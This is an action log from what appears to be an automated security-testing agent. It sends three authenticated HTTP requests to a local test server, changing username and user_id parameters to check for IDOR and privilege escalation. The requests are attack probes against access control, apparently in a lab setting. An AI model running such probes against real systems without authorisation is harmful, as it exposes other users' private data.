# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"若返回管理员姓名/页面内容则存在用户级越权","identifier":"dashboard_admin","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.aw10MQ.XR7UGs9W4JWu1WqjZIBhjnXDJzA"},"method":"GET","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32911/dashboard?username=admin"},"reason":"测试 dashboard 的 username 参数是否能渲染其他用户信息","tool_name":"do_http_request"},{"expectations":"对比基线订单列表是否变化","identifier":"orders_user_id_param","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.aw10MQ.XR7UGs9W4JWu1WqjZIBhjnXDJzA"},"method":"GET","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32911/orders?user_id=1"},"reason":"测试 /orders 是否信任 user_id 查询参数","tool_name":"do_http_request"},{"expectations":"若返回其他用户归档则存在 IDOR","identifier":"orders_archive_user_id_param","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.aw10MQ.XR7UGs9W4JWu1WqjZIBhjnXDJzA"},"method":"GET","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32911/orders_archive?user_id=1"},"reason":"测试 /orders_archive 是否信任 user_id 查询参数","tool_name":"do_http_request"}],"identifier":"probe_user_idor_params"}
```

